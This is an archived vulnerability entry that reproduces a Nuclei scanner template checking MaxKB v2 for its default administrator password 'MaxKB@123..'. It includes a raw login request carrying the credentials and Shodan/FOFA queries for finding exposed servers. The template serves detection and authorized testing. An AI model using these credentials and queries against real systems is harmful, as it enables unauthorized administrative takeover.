---
title: 'maxkb-default-login: MaxKB - Default Login'
cve: ''
severity: 高危
type: ''
vendor: 1panel
product: maxkb
published: '2026-11-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/maxkb/maxkb-default-login.yaml
biupoc_url: https://poc.biu.life/ti/l4hzuSfvJabOvDWo6fbMO1MfoYA6do3QEUrtaKFDcOXj_4E3hfynsCpJw5SXyYQZ2gDvlH9Rw_EuIks
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/maxkb/maxkb-default-login.yaml
---

# maxkb-default-login: MaxKB - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/l4hzuSfvJabOvDWo6fbMO1MfoYA6do3QEUrtaKFDcOXj_4E3hfynsCpJw5SXyYQZ2gDvlH9Rw_EuIks) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：maxkb
- **收录日期**：2026-11-16
- **PoC 状态**：Public

## 描述

MaxKB v2 creates the built-in administrator account admin with the default password MaxKB@123.. on first start, and the password remains valid until it is changed. An attacker who logs in with these credentials gains full administrative control over the knowledge bases, LLM model providers, applications and user accounts.

## PoC

```yaml
id: maxkb-default-login

info:
  name: MaxKB - Default Login
  author: s4e-io
  severity: high
  description: |
    MaxKB v2 creates the built-in administrator account admin with the default password MaxKB@123.. on first start, and the password remains valid until it is changed. An attacker who logs in with these credentials gains full administrative control over the knowledge bases, LLM model providers, applications and user accounts.
  reference:
    - https://github.com/1Panel-dev/MaxKB/blob/v2.10.8-lts/README.md
    - https://github.com/1Panel-dev/MaxKB/blob/v2.10.8-lts/apps/users/migrations/0001_initial.py
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    verified: true
    vendor: 1panel
    product: maxkb
    shodan-query: http.title:"MaxKB"
    fofa-query: title="MaxKB"
  tags: maxkb,1panel,default-login,vuln

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}/admin/"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "<title>MaxKB</title>")'
        condition: and
        internal: true

  - raw:
      - |
        POST /admin/api/user/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"username":"{{username}}","password":"{{password}}"}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - MaxKB@123..

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'regex("\"code\"\\s*:\\s*200\\s*,", body)'
          - 'regex("\"token\"\\s*:\\s*\"[^\"]{20,}\"", body)'
          - 'contains(header, "mk_file_auth=")'
        condition: and

    extractors:
      - type: dsl
        dsl:
          - username + ":" + password
# digest: 4b0a00483046022100ba8baeeb10b2dbc90ddbc2eb5d702d001c0d73cfcd4c31646bd5c8617274262c02210089ff3bdc180e9162af6287d2b923649a784243f7dac3264e27862e2564f7176f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_maxkb-default-login-maxkb-default-login.yaml`](../../pocs/2026/2026_maxkb-default-login-maxkb-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/maxkb/maxkb-default-login.yaml
